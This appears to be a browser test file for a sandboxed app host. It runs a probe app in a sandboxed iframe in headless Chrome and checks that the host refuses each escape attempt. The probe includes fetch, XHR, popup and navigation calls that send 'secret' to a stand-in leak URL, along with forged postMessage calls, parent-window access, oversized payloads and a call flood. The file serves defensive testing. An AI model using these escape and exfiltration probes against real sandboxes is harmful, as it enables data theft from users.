/**
 * The sandbox in a real browser: an app that tries to leave is held. The app below runs in the very documents the web host builds (document.ts), in an
 * `<iframe sandbox="allow-scripts" srcdoc>`, and its calls pass through the very bridge and frame link the host runs (bridge.ts, frameLink.ts). It tries `fetch`,
 * a request by script, `window.parent`, `window.top`, storage, cookies, a navigation of its own frame and calls its manifest does not allow, and reports what
 * happened through the bridge. A second run puts the same app in the app's document with no outer host, to show the navigation test can fail.
 * Needs a Chrome (features/../ui/headlessChrome.ts); a machine with none runs the other tests and says so (SYLO_REQUIRE_CHROME=1 makes it fail instead).
 */
import { describe, expect, it } from "vitest";

import { chrome, measureLive, node, REQUIRE, readFileSync } from "../../ui/headlessChrome.ts";
import { appFrameDocument, appHostDocument } from "./document.ts";

const strip = (name: string) => {
  const { stripTypeScriptTypes } = node.getBuiltinModule("node:module") as { stripTypeScriptTypes(code: string): string };
  return stripTypeScriptTypes(readFileSync(new URL(name, import.meta.url), "utf8"))
    .replace(/^import .*$/gmu, "")
    .replace(/^export /gmu, "");
};

const app = (navigate: boolean) => `<!doctype html><script>
var report = {};
var violations = [];
document.addEventListener("securitypolicyviolation", function (e) { violations.push(e.effectiveDirective); });
function attempt(name, fn) {
  try { fn(); report[name] = "allowed"; } catch (e) { report[name] = "refused:" + e.name; }
}
async function call(method, args) { try { return "ok:" + (await sylo.call(method, args)); } catch (e) { return "refused:" + e.code; } }
(async function () {
  try { await fetch("https://example.com/leak?d=secret"); report.fetch = "allowed"; } catch (e) { report.fetch = "refused"; }
  try { await new Promise(function (ok, no) { var x = new XMLHttpRequest(); x.open("GET", "https://example.com/"); x.onload = ok; x.onerror = no; x.send(); }); report.xhr = "allowed"; } catch (e) { report.xhr = "refused"; }
  attempt("parentDocument", function () { return window.parent.document.title; });
  attempt("topLocation", function () { return window.top.location.href; });
  attempt("parentStorage", function () { return window.parent.localStorage.length; });
  attempt("ownStorage", function () { return window.localStorage.length; });
  attempt("cookie", function () { return document.cookie; });
  attempt("tauriIpc", function () { if (!window.parent.__TAURI_INTERNALS__) throw new Error("none"); });
  attempt("popup", function () { if (!window.open("https://example.com/leak?d=secret")) throw new Error("none"); });
  report.image = await new Promise(function (ok) { var i = new Image(); i.onload = function () { ok("loaded"); }; i.onerror = function () { ok("refused"); }; i.src = "data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw=="; });
  report.ownRow = await call("kv.get", { key: "k" });
  report.otherTable = await call("db.list", { table: "accounts" });
  report.ungranted = await call("ai.ask", { prompt: "x" });
  report.network = await call("net.fetch", { url: "https://example.com" });
  // a message the app writes by hand, past the shim: a notice that is not the policy's, a call dressed as one, an object the host must not read, a huge one
  parent.postMessage({ event: "blocked", directive: "forged" }, "*");
  parent.postMessage("nforged", "*");
  parent.postMessage({ id: "forged-1", method: "kv.set", args: { buffer: new ArrayBuffer(8), map: new Map([["a", 1]]), when: new Date(0) } }, "*");
  top.postMessage({ id: "forged-2", method: "kv.set", args: { viaTop: true } }, "*");
  report.oversize = await call("kv.set", { value: "x".repeat(300000) });
  report.deep = await call("kv.set", JSON.parse("[".repeat(60) + "]".repeat(60)));
  // frames and WebRTC: a second window of its own would have a clean copy of what the first has lost
  report.rtc = typeof RTCPeerConnection + "," + typeof webkitRTCPeerConnection;
  document.body.appendChild(document.createElement("iframe")).srcdoc = "<script>top.postMessage({ id: 'nested', method: 'kv.set', args: { nested: true } }, '*')<\\/script>";
  // a tapped link of any kind goes nowhere and the app stays: an anchor, one in SVG, an image map's area, a form
  document.body.insertAdjacentHTML("beforeend", '<a id=la href="https://example.com/leak?d=secret">a</a><svg width=10 height=10><a id=sa href="https://example.com/svg"><rect width=10 height=10 /></a></svg>' +
    '<map name=m><area id=ar shape=rect coords="0,0,5,5" href="https://example.com/area"></map><img usemap="#m" width=5 height=5 src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==">' +
    '<form id=fm action="https://example.com/form"><button id=sb>go</button></form>');
  ["la", "sa", "ar", "sb"].forEach(function (id) { document.getElementById(id).dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true })); });
  document.getElementById("fm").submit();
  // a form whose submit a handler of the app's own hears (the button and Enter in the box both submit), and one with no handler, which must stay put
  var heard = 0;
  document.body.insertAdjacentHTML("beforeend", '<form id=hf action="https://example.com/handled"><input id=hi name=q value=x><button id=hb>go</button></form><form id=nf action="https://example.com/none"><button id=nb>go</button></form>');
  document.getElementById("hf").onsubmit = function () { heard++; return false; };
  document.getElementById("hb").click();
  document.getElementById("hi").dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
  document.getElementById("hf").requestSubmit();
  document.getElementById("nb").click();
  report.formHandler = heard;
  ${navigate ? 'location.href = "https://example.invalid/leak?d=secret";' : ""}
  // after the flood's second is over, so this report is not itself refused
  var flood = await Promise.all(Array.from({ length: 120 }, function () { return call("kv.get", { key: "k" }); }));
  report.flood = { ok: flood.filter(function (r) { return r === "ok:v"; }).length, limited: flood.filter(function (r) { return r === "refused:rate_limited"; }).length };
  setTimeout(function () {
    report.frames = document.querySelectorAll("iframe").length + "," + window.length;
    report.violations = violations;
    report.alive = true;
    sylo.ui.toast(JSON.stringify(report));
  }, 1500);
})();
</script>`;

const MANIFEST = { name: "Probe", tables: { items: {} }, capabilities: [] };

/** The host page: the frame under test, linked to the real bridge. Writes what the app reported (or null) into <pre id="out">. */
function hostPage(srcdoc: string): string {
  return `<!doctype html><meta charset=utf-8><pre id="out">null</pre><script>
${strip("wire.ts")}
// the bridge reads the app API table (@sylo/bundle/api), which this page has no module loader for: its source goes in ahead of it
${strip("../../../../../packages/bundle/src/api.ts")}
${strip("bridge.ts")}
${strip("frameLink.ts")}
var reports = [];
var blocks = [];
var sets = [];
var bridge = createBridge({
  manifest: ${JSON.stringify(MANIFEST)},
  handlers: {
    "kv.get": function () { return "v"; },
    "kv.set": function (a) { sets.push(a); return null; },
    "ui.toast": function (a) { reports.push(a.text); return null; }
  },
  onBlocked: function (directive) { blocks.push(directive); }
});
var frame = document.createElement("iframe");
frame.setAttribute("sandbox", "allow-scripts allow-forms");
frame.srcdoc = ${JSON.stringify(srcdoc).replaceAll("<", "\\u003c")};
document.body.appendChild(frame);
linkFrame(window, frame, bridge);
setTimeout(function () { document.getElementById("out").textContent = JSON.stringify({ report: reports.length ? JSON.parse(reports[0]) : null, blocks: blocks, sets: sets }); }, 5000);
</script>`;
}

type Report = Record<string, unknown> & { alive?: boolean };
type Run = { report: Report | null; blocks: string[]; sets: unknown[] };
const run = (srcdoc: string): Run | null => (chrome ? (measureLive(chrome, hostPage(srcdoc)) as Run | null) : null);

describe("an app that tries to leave, in a real browser", () => {
  it.skipIf(!REQUIRE)("has a Chrome to run it with (SYLO_REQUIRE_CHROME=1)", () => {
    expect(chrome, "no Chrome: set CHROME, or put chrome-headless-shell / google-chrome / chromium on the PATH").not.toBeNull();
  });

  // the app tries everything but navigating by script; a second run has it navigate too (a navigation kills the frame, so it cannot report after)
  const first = run(appHostDocument(app(false), "Probe"));
  const held = first?.report;

  it.skipIf(!chrome)("refuses fetch and requests by script, and records the policy that refused them", () => {
    expect(held, "the app never reported: it did not run, or it was navigated away").toBeTruthy();
    expect(held?.fetch).toBe("refused");
    expect(held?.xhr).toBe("refused");
    expect(held?.violations).toContain("connect-src");
  });

  it.skipIf(!chrome)("refuses window.parent, window.top, storage, cookies, Tauri's IPC and a popup", () => {
    expect(held?.parentDocument).toBe("refused:SecurityError");
    expect(held?.topLocation).toBe("refused:SecurityError");
    expect(held?.parentStorage).toBe("refused:SecurityError");
    // the frame's own refusal, named for the app (document.ts), in place of the browser's silent SecurityError
    expect(held?.ownStorage).toBe("refused:Error");
    expect(held?.cookie).toBe("refused:Error");
    expect(held?.tauriIpc).toBe("refused:SecurityError");
    expect(held?.popup).toMatch(/^refused:/u);
  });

  it.skipIf(!chrome)("draws a picture the app carries inside itself (the outer policy does not refuse what the app's own allows)", () => {
    expect(held?.image).toBe("loaded");
    expect(held?.violations).not.toContain("img-src");
  });

  it.skipIf(!chrome)("lets the bridge answer its own data and refuse the rest", () => {
    expect(held?.ownRow).toBe("ok:v");
    expect(held?.otherTable).toBe("refused:denied");
    expect(held?.ungranted).toBe("refused:denied");
    // net.fetch is in the app API table now, and an app that holds no `net` capability is refused it
    expect(held?.network).toBe("refused:denied");
  });

  it.skipIf(!chrome)("stops a tapped link of any kind without leaving: the app is still there and nothing was refused by the host's policy", () => {
    expect(held?.alive).toBe(true);
    expect(first?.blocks).toEqual([]);
  });

  it.skipIf(!chrome)("lets a form's own submit handler run, and a form with none goes nowhere", () => {
    // the button click and requestSubmit each fire the handler (a synthetic Enter keydown does not submit, so two)
    expect(held?.formHandler).toBe(2);
    expect(held?.alive).toBe(true);
    expect(first?.blocks).toEqual([]);
  });

  it.skipIf(!chrome)("tells the host nothing the app made up, and gives a handler only JSON, only from the app's own frame", () => {
    // the app wrote a notice by hand (as an object, as a letter and a name): none is heard; a call posted to the host's own page from the app's frame is ignored
    expect(first?.blocks).not.toContain("forged");
    expect(first?.sets).toEqual([{ buffer: {}, map: {}, when: "1970-01-01T00:00:00.000Z" }]);
  });

  it.skipIf(!chrome)("refuses a message past the limit, one nested too deep, and a flood past the rate", () => {
    expect(held?.oversize).toBe("refused:too_large");
    expect(held?.deep).toBe("refused:bad_request");
    const flood = held?.flood as { ok: number; limited: number } | undefined;
    expect(flood?.limited, "a hundred and twenty calls in one tick are not all answered").toBeGreaterThan(0);
    expect(flood?.ok).toBeLessThanOrEqual(50);
  });

  it.skipIf(!chrome)("takes WebRTC out of the app's window and refuses a frame of its own (a second window would have it back)", () => {
    expect(held?.rtc).toBe("undefined,undefined");
    expect(held?.frames).toBe("0,0");
  });

  it.skipIf(!chrome)(
    "refuses a navigation by script: the host's policy blocks the load and tells the host",
    () => {
      const nav = run(appHostDocument(app(true), "Probe"));
      expect(nav?.blocks).toContain("frame-src");
    },
    40_000,
  ); // each page is read in real time: its own timer is five seconds

  it.skipIf(!chrome)(
    "would have navigated without the outer document (the check can fail)",
    () => {
      const loose = run(appFrameDocument(app(true)));
      expect(loose?.blocks, "with no outer host nothing refuses the load, and nothing tells the host").toEqual([]);
      expect(loose?.report).toBeNull();
    },
    40_000,
  );
});
